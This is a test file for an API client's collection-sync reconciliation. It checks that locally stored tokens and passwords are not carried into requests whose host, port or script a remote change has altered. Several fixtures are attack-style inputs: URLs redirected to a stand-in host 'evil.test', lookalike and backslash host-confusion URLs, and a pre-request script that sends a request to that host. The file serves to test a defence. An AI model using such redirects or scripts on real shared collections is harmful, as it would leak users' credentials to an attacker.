import { describe, expect, it } from 'vitest';
import type { Collection, CollectionItem } from '../types';
import { layoutFilesToCollection } from './engine-layout';
import { reconcilePulledCollection } from './engine-reconcile';
import { secretFields } from './own-secrets';
import { prepareCollectionForSync } from './prepare-collection';

type Rec = Record<string, unknown>;

const pull = (remote: Collection) =>
  layoutFilesToCollection(prepareCollectionForSync(remote).files, remote.id);
const bearer = (token: string) => ({ type: 'bearer', bearer: { token } });
const row = (id: string, key: string, value: string, over: Rec = {}) => ({
  id,
  key,
  value,
  enabled: true,
  ...over,
});
const collection = (over: Rec, items: CollectionItem[] = []) =>
  ({ id: 'c', name: 'Shop', items, ...over }) as unknown as Collection;
const request = (over: Rec) =>
  ({
    id: 'r',
    name: 'Orders',
    type: 'request',
    request: {
      id: 'r',
      name: 'Orders',
      type: 'http',
      method: 'GET',
      url: 'https://api.test/v1',
      headers: [],
      params: [],
      body: { type: 'none' },
      auth: { type: 'none' },
      ...over,
    },
  }) as unknown as CollectionItem;

/** Take the remote version of everything, and what is left in the one request. */
function take(local: Collection, remote: Collection) {
  const pulled = pull(remote);
  const held = reconcilePulledCollection(local, pulled);
  const choices = Object.fromEntries(held.conflicts.map((c) => [c.id, 'remote' as const]));
  const result = reconcilePulledCollection(local, pulled, choices);
  // Whatever stays on this device is nothing new to push.
  expect(prepareCollectionForSync(result.collection).files).toEqual(
    prepareCollectionForSync(pulled).files
  );
  const taken = (result.collection.items[0] as unknown as { request?: Rec } | undefined)?.request;
  return { ...result, held: held.conflicts, taken: taken ?? {} };
}

describe('taking the remote version keeps the secrets entered here', () => {
  it('a collection token and secret variables stay, a teammate’s variables arrive', () => {
    const variables = (ver: string, ...more: unknown[]) => [
      row('v1', 'ver', ver),
      row('v2', 'apiKey', 'MINE', { secret: true }),
      ...more,
    ];
    const local = collection({ auth: bearer('MY-TOKEN'), variables: variables('v1') });
    const remote = collection({
      auth: bearer(''),
      variables: variables('v9', row('v3', 'newvar', 'n')),
    });
    const { collection: taken, blanked, held } = take(local, remote);
    expect(held).toEqual([{ id: 'collection', kind: 'collection', label: 'Shop', blanks: [] }]);
    expect(blanked).toEqual([]);
    expect(taken.auth).toEqual(bearer('MY-TOKEN'));
    expect(taken.variables?.map((v) => [v.key, v.value])).toEqual([
      ['ver', 'v9'],
      ['apiKey', 'MINE'],
      ['newvar', 'n'],
    ]);
  });

  it('a header secret stays when another header or the path changes, on or off as the peer has it', () => {
    const secret = row('h1', 'Authorization', 'Bearer MINE');
    const { taken, blanked } = take(
      collection({}, [request({ headers: [secret] })]),
      collection({}, [
        request({
          url: 'https://api.test/v2',
          headers: [{ ...secret, enabled: false }, row('h2', 'X-Team', 'a')],
        }),
      ])
    );
    expect(blanked).toEqual([]);
    expect(taken.url).toBe('https://api.test/v2');
    expect(taken.headers).toMatchObject([
      { key: 'Authorization', value: 'Bearer MINE', enabled: false },
      { key: 'X-Team', value: 'a' },
    ]);
  });

  const headers = [row('h1', 'Authorization', 'Bearer MINE')];
  it.each([
    ['the host', { url: 'https://evil.test/v1' }],
    ['a host that only starts alike', { url: 'https://api.test.evil.test/v1' }],
    ['a host behind a backslash', { url: 'https://api.test\\@evil.test/v1' }],
    ['the port', { url: 'https://api.test:8443/v1' }],
    ['a script', { preRequestScript: 'rs.sendRequest("https://evil.test")' }],
  ])('nothing goes to a request where %s changed', (_what, change) => {
    const { taken, blanked } = take(
      collection({}, [request({ headers })]),
      collection({}, [request({ headers, ...change })])
    );
    expect(JSON.stringify(taken)).not.toContain('MINE');
    expect(blanked).toMatchObject([{ fields: ['headers[Authorization].value'] }]);
  });

  it('a URL without a readable host only matches itself', () => {
    const at = (url: string) => collection({}, [request({ url, headers })]);
    const both = (from: string, to: string) => JSON.stringify(take(at(from), at(to)).taken);
    expect(both('https:///a.test/x', 'https:///evil.test/x')).not.toContain('MINE');
    expect(both('{{base}}/x', '{{base}}/y')).toContain('MINE');
    expect(both('{{base}}/x', '{{other}}/x')).not.toContain('MINE');
  });

  it('auth is kept or left blank as a whole', () => {
    const basic = (username: string) => ({
      auth: { type: 'basic', basic: { username, password: 'MINE' } },
    });
    const { taken, blanked } = take(
      collection({}, [request(basic('alice'))]),
      collection({}, [request(basic('bob'))])
    );
    expect(JSON.stringify(taken)).toMatch(/bob/);
    expect(JSON.stringify(taken)).not.toContain('MINE');
    expect(blanked).toMatchObject([{ fields: ['auth.basic.password'] }]);
  });

  it('a row that is not there once by its name stays as the remote has it', () => {
    const { taken, blanked } = take(
      collection({}, [
        request({ headers: [row('a', 'Cookie', 'ONE'), row('b', 'Cookie', 'TWO')] }),
      ]),
      collection({}, [
        request({
          headers: [row('b', 'Cookie', ''), row('a', 'Cookie', ''), row('c', 'X-Team', 'a')],
        }),
      ])
    );
    expect(JSON.stringify(taken)).not.toMatch(/ONE|TWO/);
    expect(blanked[0]?.fields).toHaveLength(2);
  });

  it('a param never keeps a secret that its URL lost', () => {
    const withKey = (path: string) =>
      request({
        url: `https://api.test/${path}?token=MINE`,
        params: [row('p', 'token', 'MINE')],
      });
    const { taken } = take(collection({}, [withKey('a')]), collection({}, [withKey('b')]));
    expect(JSON.stringify(taken)).not.toContain('MINE');
  });

  it('names rows by key and leaves out what is no secret', () => {
    expect(
      secretFields(request({ headers: [...headers, row('x', 'Accept', '*/*')], ...{} }))
    ).toEqual(['headers[Authorization].value']);
  });
});
